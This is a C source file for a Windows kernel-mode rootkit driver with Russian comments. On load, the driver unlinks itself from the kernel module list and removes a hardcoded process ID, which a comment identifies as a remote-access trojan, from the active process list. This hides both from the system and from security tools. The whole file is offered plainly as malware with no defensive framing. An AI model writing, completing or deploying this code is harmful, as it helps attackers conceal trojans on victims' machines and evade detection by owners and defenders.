#include <ntifs.h>
#include <ntddk.h>

#define ACTIVE_PROCESS_LINKS_OFFSET 0x448 
#define MODULE_LIST_OFFSET 0x028 // Смещение в структуре LDR_DATA_TABLE_ENTRY (зависит от версии Windows)

ULONG g_HidePid = 0;

VOID UnloadDriver(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
    DbgPrint("[Rootkit] Unloaded.\n");
}

// Скрываем наш драйвер из памяти
VOID HideDriver(PDRIVER_OBJECT pDriverObject) {
    PLIST_ENTRY moduleList = (PLIST_ENTRY)pDriverObject->DriverSection;
    
    // Вырезаем наш драйвер из списка
    PLIST_ENTRY prev = moduleList->Blink;
    PLIST_ENTRY next = moduleList->Flink;
    
    next->Blink = prev;
    prev->Flink = next;
    
    // Зануляем указатель в объекте драйвера, чтобы система не крашнулась
    pDriverObject->DriverSection = NULL;
    DbgPrint("[Rootkit] Driver hidden from module list.\n");
}

// Скрываем процесс
NTSTATUS HideProcess() {
    PEPROCESS current_proc = PsGetCurrentProcess();
    PLIST_ENTRY list_entry = (PLIST_ENTRY)((ULONG_PTR)current_proc + ACTIVE_PROCESS_LINKS_OFFSET);
    PLIST_ENTRY next_entry = list_entry->Flink;

    while (next_entry != list_entry) {
        PEPROCESS target_proc = (PEPROCESS)((ULONG_PTR)next_entry - ACTIVE_PROCESS_LINKS_OFFSET);
        ULONG current_pid = (ULONG)(ULONG_PTR)PsGetProcessId(target_proc);

        if (current_pid == g_HidePid) {
            PLIST_ENTRY blink = next_entry->Blink;
            PLIST_ENTRY flink = next_entry->Flink;
            blink->Flink = flink;
            flink->Blink = blink;
            DbgPrint("[Rootkit] Process PID %lu hidden.\n", current_pid);
            return STATUS_SUCCESS;
        }
        next_entry = next_entry->Flink;
    }
    return STATUS_NOT_FOUND;
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    DriverObject->DriverUnload = UnloadDriver;
    
    // Скрываем драйвер сразу при загрузке
    HideDriver(DriverObject);

    g_HidePid = 4321; // Тут должен быть PID процесса RAT
    HideProcess();

    return STATUS_SUCCESS;
}
